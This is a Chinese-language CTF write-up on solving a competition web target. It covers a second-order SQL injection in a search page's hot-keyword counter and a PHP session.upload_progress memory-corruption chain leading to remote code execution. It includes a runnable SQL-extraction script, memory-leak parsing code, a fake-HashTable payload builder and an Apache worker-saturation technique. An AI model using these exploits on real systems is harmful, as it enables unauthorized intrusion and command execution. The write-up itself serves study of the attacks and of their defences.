---
title: 强网拟态-webl1-php2shell
published: 2026-12-15
description: "广告位招租"
tags: ["php", "CTF"]
draft: false
---

> 本文记录授权赛事靶场中的解题过程。目标是一套公告门户，提供公告查看和搜索功能。L1 一共有两枚 Flag：第一枚位于数据库配置表，第二枚位于 Web 容器文件系统。

## 0x00 结果速览

| 阶段 | 漏洞 | 结果 |
| --- | --- | --- |
| Flag 1 | 热门搜索中的二次 SQL 注入 | `flag{************************}` |
| Flag 2 | PHP 8.5.11 `session.upload_progress` OOM/UAF 到 RCE | `flag{************************}` |

完整利用链如下：

```text
普通搜索写入 search_log
  -> 热门搜索重新拼接已存储关键词
  -> 二次 SQL 注入
  -> 数字回显分块读取 sys_config.flag

PHP session.upload_progress multipart 请求
  -> OOM 后遗留悬空会话状态
  -> Set-Cookie 越界泄漏 Zend MM main
  -> 泄漏 live HashTable.pDestructor
  -> 解析 libphp 和 zif_system
  -> 伪造 HashTable
  -> 析构路径调用 system
  -> 读取 /flag/*
```

## 0x01 信息收集

站点公开入口很少：

```text
GET /                         公告列表
GET /notice.php?id=1          公告详情
GET /search.php?q=维护        公告搜索
```

响应头给出了关键环境：

```text
Apache/2.4.69 (Debian)
PHP/8.5.11
```

公告编号 `1` 到 `6` 均为正常公开内容，继续递增是 404。`id` 参数会先转整数，常见的数字型 SQL 注入没有效果。真正有差异的是搜索页：它除了显示本次搜索结果，还会显示五个热门关键词及各自的“相关公告数量”。

例如：

```html
<li>维护 <span class="meta">(相关公告 1 条)</span></li>
```

这个数字后来成为两枚 Flag 之间的第一个突破口。

---

## 0x02 Flag 1：热门搜索二次 SQL 注入

### 2.1 漏洞成因

搜索逻辑可以拆成两步：

1. 当前请求的 `q` 用于检索公告，并写入 `search_log`；
2. 页面读取热门词，再为每个词计算“相关公告数量”。

当前搜索使用了安全处理，因此恶意关键词本身不会立刻改变结果。但是热门词计数阶段把数据库中已经存储的关键词重新拼进 SQL，形成二次注入。

可以将其抽象为：

```php
// 第一次使用：参数化查询，基本安全
$stmt = $db->prepare('SELECT ... WHERE title LIKE ? OR body LIKE ?');

// 关键词随后被记录
$save = $db->prepare('INSERT INTO search_log ...');

// 第二次使用：从数据库取出后直接拼接
$sql = "SELECT COUNT(*) FROM notices
        WHERE title LIKE '%{$stored_keyword}%'
           OR body  LIKE '%{$stored_keyword}%'";
```

漏洞不在“写入”本身，而在可信边界判断错误：从数据库读出的内容仍然可能是攻击者输入。

### 2.2 真假条件验证

先提交真条件：

```text
zzzxxy%' OR 1=1 -- 
```

当它进入热门词前五后，页面显示：

```text
相关公告 6 条
```

再提交假条件：

```text
zzzxxy%' OR 1=2 -- 
```

对应计数变为：

```text
相关公告 0 条
```

这说明热门计数查询可控。为了把计数位置变成任意数字回显，使用：

```text
zzzxxy%' HAVING 1=0 UNION SELECT 42 -- 
```

页面最终显示：

```text
相关公告 42 条
```

至此得到一个只能显示十进制整数、但非常稳定的标量回显通道。

### 2.3 枚举数据库

通过同一通道依次读取：

```sql
DATABASE()
information_schema.tables
information_schema.columns
```

当前库为 `portal`，关键表为：

```text
notices
search_log
sys_config
```

`sys_config` 的关键列为：

```text
k
v
```

Flag 对应的标量是：

```sql
(SELECT v FROM sys_config WHERE k='flag' LIMIT 1)
```

### 2.4 将字符串塞进整数回显

热门计数只能显示数字，不能直接显示字符串。这里把结果每 6 字节切一块：

```sql
CONV(
    HEX(
        SUBSTRING(
            (SELECT v FROM sys_config WHERE k='flag' LIMIT 1),
            1,
            6
        )
    ),
    16,
    10
)
```

6 字节最大值为 `2^48-1`，可以被 MySQL 的整数与十进制字符串安全表示。读到数字后，在本地按大端序还原即可。

本次共得到七个十进制分块。具体数值不公开，形式如下：

```text
<chunk_1_decimal>
<chunk_2_decimal>
<chunk_3_decimal>
<chunk_4_decimal>
<chunk_5_decimal>
<chunk_6_decimal>
<chunk_7_decimal>
```

每块的还原方式如下：

```python
>>> chunk_value.to_bytes(chunk_size, "big")
b'......'
```

拼接全部分块得到：

```text
flag{************************}
```

### 2.5 可直接运行的独立提取脚本

下面的脚本不依赖第三方库。它会把指定标量按 6 字节分块，通过热门计数读回并直接打印结果。

```python
#!/usr/bin/env python3
from __future__ import annotations

import html
import re
import time
from urllib.error import HTTPError
from urllib.parse import urlencode
from urllib.request import ProxyHandler, Request, build_opener

TARGET = "http://172.29.60.14/search.php"
SCALAR = "(SELECT v FROM sys_config WHERE k='flag' LIMIT 1)"

HOT_RE = re.compile(
    r'<li>(.*?)\s+<span class="meta">\(相关公告\s*(.*?)\s*条\)</span></li>',
    re.DOTALL,
)

opener = build_opener(ProxyHandler({}))


def read_number(expression: str) -> int:
    payload = f"zzzxxy%' HAVING 1=0 UNION SELECT {expression} -- "
    if len(payload.encode()) > 200:
        raise ValueError("payload 超过已验证的输入长度")

    for attempt in range(1, 31):
        url = TARGET + "?" + urlencode({"q": payload})
        request = Request(url, headers={"User-Agent": "L1-SQL-reader/1.0"})
        try:
            response = opener.open(request, timeout=8)
        except HTTPError as error:
            response = error

        with response:
            status = response.status
            body = response.read().decode("utf-8", "replace")

        if status != 200:
            raise RuntimeError(f"HTTP {status}，停止请求并先恢复热门词")

        for term, number in HOT_RE.findall(body):
            if html.unescape(term).strip() == payload.strip():
                return int(html.unescape(number).strip())

        time.sleep(0.6)

    raise RuntimeError("payload 未进入热门词前五")


def read_scalar(sql_scalar: str) -> bytes:
    length = read_number(f"LENGTH({sql_scalar})")
    if not 0 <= length <= 256:
        raise RuntimeError(f"异常长度：{length}")

    result = bytearray()
    for offset in range(0, length, 6):
        size = min(6, length - offset)
        expression = (
            "CONV(HEX(SUBSTRING("
            f"{sql_scalar},{offset + 1},{size}"
            ")),16,10)"
        )
        number = read_number(expression)
        block = number.to_bytes(size, "big")
        print(f"offset={offset + 1:02d} number={number} block={block!r}")
        result.extend(block)
    return bytes(result)


if __name__ == "__main__":
    data = read_scalar(SCALAR)
    print(data.decode("utf-8", "replace"))
```

### 2.6 清理错误热门词

如果一个语法错误的 payload 进入前五，热门计数会让整个搜索页返回 500。恢复方法是连续提交若干正常短词，把错误词挤出前五。恢复后先确认：

```bash
curl --noproxy '*' -i 'http://172.29.60.14/search.php?q=维护'
```

---

## 0x03 为什么数据库里没有第二枚 Flag

拿到第一枚 Flag 后，我继续检查了：

```text
portal 全部表与列
information_schema
performance_schema 可见对象
sys 数据库可读配置
数据库账户与权限
secure_file_priv
插件/UDF 相关元数据
```

数据库里没有第二枚 Flag，应用账户也没有一条稳定、通用的 FILE/UDF 提权链。公告、备份、XSS/bot 等方向同样没有形成可验证结果。

此时应该回到 Web 运行时。响应头中的 PHP 版本非常新，而 `session.upload_progress` 默认在请求初始化前参与 multipart 处理，最终把方向收敛到 PHP 内存安全问题。

---

## 0x04 Flag 2：PHP 8.5.11 OOM/UAF 到 RCE

### 4.1 环境与前提

目标的精确环境为：

```text
Apache 2.4.69 Debian
PHP 8.5.11 NTS + mod_php
memory_limit = 16M
post_max_size = 8M
display_errors = Off
session.upload_progress.enabled = On
MaxRequestWorkers = 150
```

对应问题是 `CVE-2026-109618` 与 `CVE-2026-109619` 所涉及的 `session.upload_progress` / RFC 1867 内存安全链。

关键点在于上传进度回调发生得很早：攻击者无需登录，也不要求业务代码调用 `session_start()`。只要 PHP 接收 multipart 请求，带有 `PHP_SESSION_UPLOAD_PROGRESS` 字段，就可能进入相关路径。

### 4.2 总体思路

利用分三段：

```text
Stage 1：OOM 后重占 stale SID，泄漏 Zend MM main
Stage 2：让 live HashTable 落入泄漏窗口，解析 pDestructor 与 libphp
Stage 3：伪造 HashTable，让析构路径调用 zif_system
```

这条链不依赖：

- PHP 错误正文；
- 固定 ASLR 基址；
- SQL 写 WebShell；
- 反弹 Shell；
- 后台管理员 bot。

`display_errors=Off` 只拿走了错误信息，不会消除 Cookie 生成过程中的内存泄漏。

---

## 0x05 Stage 1：泄漏 Zend MM main

### 5.1 A 请求：在 Cookie 生成路径触发 OOM

A 请求使用 multipart 字段精确塑形：

```text
31 个：103 字节字段名，8 字节字段值
489 个：约 15000 字节字段值
310 个：231 字节字段值
4 个：15 字节字段值
PHPSESSID = NUL
PHP_SESSION_UPLOAD_PROGRESS = pwn
1 个文件字段：64 字节内容，99 字节文件名
```

请求路径额外带一个固定 15 字节 GET 键，使分配顺序保持一致：

```text
?q0000xxxxxxxxxx=Q
```

最终 OOM 点位于：

```text
zend_mm_alloc_small_slow
php_url_encode
php_session_reset_id
php_session_initialize
php_session_rfc1867_callback
```

OOM 后关键全局状态没有完整回滚，留下悬空的会话数据指针。

### 5.2 B 请求：重占悬空 SID

B 请求放置六个超大字段，页数依次为：

```text
256, 255, 256, 255, 256, 255
```

每个大字段从偏移 `0x28` 开始，每隔 `0x40` 写入伪 `zend_string`：

```text
refcount  = 2
type_info = 0x16
h         = 0
len       = 0x1000
data      = /CxxHITX
```

命中后，PHP 把越界区域当成会话 ID 发进 `Set-Cookie`。稳定响应为：

```text
HTTP 200
PHPSESSID Cookie 长度 = 4096
```

解码 Cookie 后：

```text
offset 0xfe8 : main + 0x40
offset 0xff0 : 2 MiB 对齐的 chunk link
offset 0xff8 : 2 MiB 对齐的 chunk link
```

因此：

```text
main = qword(cookie + 0xfe8) - 0x40
```

远程实际泄漏结果：

```text
main = 0x7b5118600000
```

解析时不能只看一个“像地址”的数，必须同时检查三个指针、用户态地址范围和 2 MiB 对齐关系，避免把普通数据误认成堆基址。

---

## 0x06 Stage 2：确定性泄漏 libphp

只泄漏 `main` 还不够，最终需要 `zif_system` 的地址。直接猜测 `libphp-main` 差值并不稳，因为同一镜像在不同启动中出现过：

```text
+0x1c00000
+0x1a00000
-0x3600000
-0x3800000
```

更稳定的办法是在 Cookie 越界窗口里放置仍然存活的 `HashTable`，直接读取其函数指针。

### 6.1 safe-close 布局

第二组 A/B 使用与 Stage 1 类似的大块，但作以下调整：

```text
A 的末尾 15 字节字段数：5
伪 zend_string.len：0x10000
31 字节 filler：26 个
safe-close carrier：1 个
live guard：1 个
重复键：1001
嵌套数组：100 组，每组深度 60
```

safe-close carrier 的 31 字节数据为：

```text
md->last_key = NULL
md->basedir  = md + 0x30
其余补零
```

这样 `ps_close` 可以完成，不会立刻因为无效 `basedir` 崩溃。

随后重复键 `1001` 释放与 Cookie 窗口相邻的大块。大量嵌套数组耗尽当前 main chunk 的 bin-56 run，使 live `HashTable` 头进入可见的相邻页。

### 6.2 从 64 KiB Cookie 中识别 HashTable

这一阶段稳定返回：

```text
Cookie length = 65536
```

首个有效表头位于约 `0x6fe8`。解析器对每个候选执行以下结构校验：

```text
gc.refcount == 1
gc.type_info 低字节 == IS_ARRAY
nNumOfElements <= nNumUsed <= nTableSize
nTableSize 是 2 的幂
arData 是规范用户态指针
pDestructor 是规范用户态指针
pDestructor - 0x7b47a0 页对齐
```

远程一次泄漏中共有 146 个结构支持同一个 `pDestructor`：

```text
pDestructor  = 0x7b511a7b47a0
libphp       = pDestructor - 0x7b47a0
             = 0x7b511a000000
zif_system   = libphp + 0x5996e0
             = 0x7b511a5996e0
```

下面是两个核心解析函数，足以说明地址是如何从泄漏内容中严格筛出的：

```python
import struct
from collections import Counter

ZVAL_PTR_DTOR_OFFSET = 0x7B47A0


def canonical(pointer: int) -> bool:
    return 0x10000000000 <= pointer < 0x1000000000000


def extract_main(raw: bytes) -> int:
    candidates = Counter()
    for offset in range(0, max(0, len(raw) - 23)):
        heap, next_chunk, prev_chunk = struct.unpack_from("<QQQ", raw, offset)
        main = heap - 0x40
        if not canonical(main) or main & 0x1FFFFF:
            continue
        if not canonical(next_chunk) or next_chunk & 0x1FFFFF:
            continue
        if not canonical(prev_chunk) or prev_chunk & 0x1FFFFF:
            continue
        candidates[main] += 1
    return candidates.most_common(1)[0][0] if candidates else 0


def extract_libphp(raw: bytes, main: int) -> tuple[int, int, int]:
    candidates = Counter()
    for offset in range(0, max(0, len(raw) - 0x38), 8):
        gc, flags, ardata, counts, sizes, next_free, dtor = struct.unpack_from(
            "<QQQQQQQ", raw, offset
        )
        refcount = gc & 0xFFFFFFFF
        type_info = gc >> 32
        used = counts & 0xFFFFFFFF
        elements = counts >> 32
        table_size = sizes & 0xFFFFFFFF

        if refcount != 1 or type_info & 0xFF != 7:
            continue
        if not table_size or table_size & (table_size - 1):
            continue
        if not elements <= used <= table_size:
            continue
        if not canonical(ardata) or not canonical(dtor):
            continue
        if (dtor - ZVAL_PTR_DTOR_OFFSET) & 0xFFF:
            continue

        libphp = dtor - ZVAL_PTR_DTOR_OFFSET
        if not canonical(libphp):
            continue
        if not -0x8000000 <= libphp - main <= 0x8000000:
            continue
        candidates[libphp] += 1

    if not candidates:
        return 0, 0, 0
    libphp, count = candidates.most_common(1)[0]
    if count < 8:
        return 0, 0, count
    return libphp, libphp + ZVAL_PTR_DTOR_OFFSET, count
```

---

## 0x07 Stage 3：伪造 HashTable 调用 `zif_system`

### 7.1 固定偏移

精确镜像中的固定偏移为：

```text
zval_ptr_dtor = libphp + 0x7b47a0
zif_system    = libphp + 0x5996e0
fake table    = main   + 0x690d8
```

本次地址为：

```text
fake table  = 0x7b51186690d8
zif_system  = 0x7b511a5996e0
```

这些“偏移”属于 `libphp.so` 和 PHP 用户态结构，不是 Linux 内核偏移。内核版本不同时 ASLR 基址可能变化，但前两阶段会重新泄漏真实地址，因此一般不依赖目标与实验机使用相同内核。真正必须匹配的是 PHP 构建、SAPI、架构和相关配置。

### 7.2 fake HashTable

伪表总长 167 字节。它让 `zend_hash_destroy` 进入无空洞的静态键分支，并把 `pDestructor` 设置为 `zif_system`。`Bucket.val` 一侧同时伪造成调用帧与字符串参数。

```python
import struct


def fake_table(table_address: int, system_address: int, command: bytes) -> bytes:
    if not 1 <= len(command) <= 14 or b"\0" in command:
        raise ValueError("命令必须为 1..14 字节且不能包含 NUL")

    table = bytearray(167)
    struct.pack_into("<II", table, 0x00, 1, 7)
    struct.pack_into("<II", table, 0x08, 0x10, 0xFFFFFFF8)
    struct.pack_into("<Q", table, 0x10, table_address + 0x20)
    struct.pack_into("<II", table, 0x18, 1, 1)
    struct.pack_into("<I", table, 0x20, 8)

    # pDestructor，同时被伪调用帧当作目标函数/返回值区域
    struct.pack_into("<Q", table, 0x30, system_address)
    struct.pack_into("<I", table, 0x4C, 1)

    # 第一个参数是位于 table+0x80 的伪 zend_string
    struct.pack_into("<Q", table, 0x70, table_address + 0x80)
    struct.pack_into("<I", table, 0x78, 6)  # IS_STRING
    struct.pack_into("<II", table, 0x80, 1, 0x106)
    struct.pack_into("<Q", table, 0x90, len(command))
    table[0x98:0x98 + len(command)] = command
    return bytes(table)


def carrier(table_address: int) -> bytes:
    # 15 字节 adopted carrier
    return struct.pack("<II", 1, 0x1A) + struct.pack("<Q", table_address)[:7]
```

### 7.3 Producer / Consumer 几何

Producer A：

```text
Cookie: PHPSESSID = "a" * 32
body PHPSESSID = "a" * 19
PHP_SESSION_UPLOAD_PROGRESS = "p" * 3
6 个：31 字节字段名 + 31 字节字段值
文件字段：64 字节
big 字段：28 MiB，chunked 传输
```

Cookie header 使 `send_cookie=0`，避免 Consumer 初始化时额外的 Cookie 分配破坏伪引用。

Consumer B：

```text
PHPSESSID = attacksessionid0001
PHP_SESSION_UPLOAD_PROGRESS = pwn
2 个 15 字节 filler
1 个 15 字节 carrier
15 个 167 字节 fake HashTable
```

当会话关闭路径销毁悬空引用时，控制流最终到达：

```text
zval_ptr_dtor
  -> zend_reference_destroy
  -> i_zval_ptr_dtor
  -> zend_array_destroy(fake_table)
  -> fake_table.pDestructor
  -> zif_system(command)
```

---

## 0x08 最难的工程问题：让六个请求落到正确的 worker

漏洞状态属于单个 Apache prefork 子进程。目标共有 150 个 worker，并且比赛中还有其他请求并发进入。如果只是连续发送 A/B，它们经常落到不同 child；即使偶尔落到同一个，也会被队友请求插入中间，破坏堆状态。

实测结果：

```text
149 条不完整 POST：普通 GET 仍可通过
150 条不完整 POST：普通 GET 被阻塞
```

因此总容量恰好为 150。

最初每 8 秒补 1 字节维持 holder，但 Apache 的 `RequestReadTimeout` 会按最低上传速率关闭连接。改为每 4 秒补 4096 字节后，149 个 holder 可以稳定存活。

OOM 请求又会返回 `HTTP/1.0 500` 与 `Connection: close`，所以不能依靠同一 keep-alive 连接绑定 child。最终使用监听队列顺序绑定：

1. 打开 149 个 holder，占住 149 个 worker；
2. 打开第 150 条 gate 连接，占住最后一个 worker；
3. 依次建立六条连接，只发送请求头，让它们排进监听队列；
4. 关闭 gate，释放唯一 worker；
5. 按顺序放行六条请求体并等待该请求结束；
6. 关闭全部 holder。

六个请求依次是：

```text
1. normalize A
2. normalize B
3. hard-crash A
4. hard-crash B
5. fire producer A
6. fire consumer B
```

伪代码如下：

```python
holders = open_incomplete_posts(
    count=149,
    content_length=1_048_576,
    heartbeat_bytes=4096,
    heartbeat_interval=4.0,
)

gate = open_incomplete_post()

queued = [
    QueuedRequest(normalize_a, chunked=True),
    QueuedRequest(normalize_b, chunked=True),
    QueuedRequest(hard_crash_a, chunked=False),
    QueuedRequest(hard_crash_b, chunked=False),
    QueuedRequest(fire_a, chunked=True, cookie="a" * 32),
    QueuedRequest(fire_b, chunked=True),
]

for request in queued:
    request.connect_and_send_headers_only()

gate.close()

for request in queued:
    request.release_body()
    request.drain_response()

close_all(holders)
```

这里的关键不是“并发越大越好”，而是利用饱和后的 accept 队列，把状态型 A/B 请求变成确定顺序。

---

## 0x09 从 RCE 到第二枚 Flag

先用最短的无副作用命令验证执行：

```text
env
```

成功响应中出现：

```text
HOSTNAME=bc74686eddbd
PWD=/var/www/html
PHP_VERSION=8.5.11
```

随后尝试：

```sh
cat /f*>qf
```

`qf` 被创建但为空。原因是根目录下的目标是 `/flag` 目录，而不是名为 `/flag...` 的普通文件。

于是先枚举根目录：

```sh
ls -la />ql
```

回读 `/ql` 得到：

```text
drwxr-xr-x   2 root root 4096 Dec  3 22:12 flag
```

最后使用恰好 14 字节的命令：

```sh
cat /flag/*>q2
```

即使命令执行后的终端 HTTP 响应因为 child 崩溃而为空，落地文件仍然成功生成。独立请求：

```http
GET /q2 HTTP/1.1
Host: 172.29.60.14
Connection: close
```

响应为：

```http
HTTP/1.1 200 OK
Content-Length: <redacted>

flag{************************}
```

利用结束后执行：

```sh
rm qf ql q2
```

再次访问三个路径，均返回 404。

---

## 0x0A 可靠性检查与失败判据

这条链会制造大量 500、RST 和 child replacement，因此不能把“连接断开”误判为成功。可靠性检查如下：

- holder 数量不足 149：立即放弃本轮；
- Stage 1 A 不返回 500：不继续；
- Stage 1 B 没有 4096 字节 Cookie 或结构校验失败：不继续；
- Stage 2 B 没有 65536 字节 Cookie：不继续；
- 少于 8 个有效 `HashTable` 支持同一 `pDestructor`：不进入 RCE；
- 500、RST、空响应均不算命令执行成功；
- 只接受独立 HTTP GET 回读的新文件作为 proof；
- Apache master 重启后，旧地址全部作废，必须重新泄漏。

在精确镜像中做过多次独立 master/container 重启验证：

```text
6 次：main + pDestructor 泄漏均得到 146 个一致 HashTable
5 次：完整泄漏 + carrier 均一次执行成功
```

---

## 0x0B 总结

这道题的两枚 Flag 分别考查了完全不同的“共模”问题。

第一条链的本质是数据流中的信任错误：

```text
攻击者输入 -> 安全存储 -> 被当成可信数据重新拼接
```

数据库并不会因为数据“已经入库”就自动变得可信。二次使用仍应参数化。

第二条链的难点则不只是内存破坏本身，而是把实验室 PoC 变成高并发远程环境中的确定性利用：

- 关闭错误显示后改用 Cookie 内存泄漏；
- 不猜 ASLR 差值，直接从 live `HashTable` 解析函数指针；
- 不依赖同一 keep-alive，利用 prefork 饱和与监听队列绑定六个请求；
- 不把 500/RST 当成功，只用独立 HTTP proof 验证；
- 最终命令受到 14 字节限制，需要先枚举再用短路径回显。

最终结果：

```text
Flag 1: flag{************************}
Flag 2: flag{************************}
```
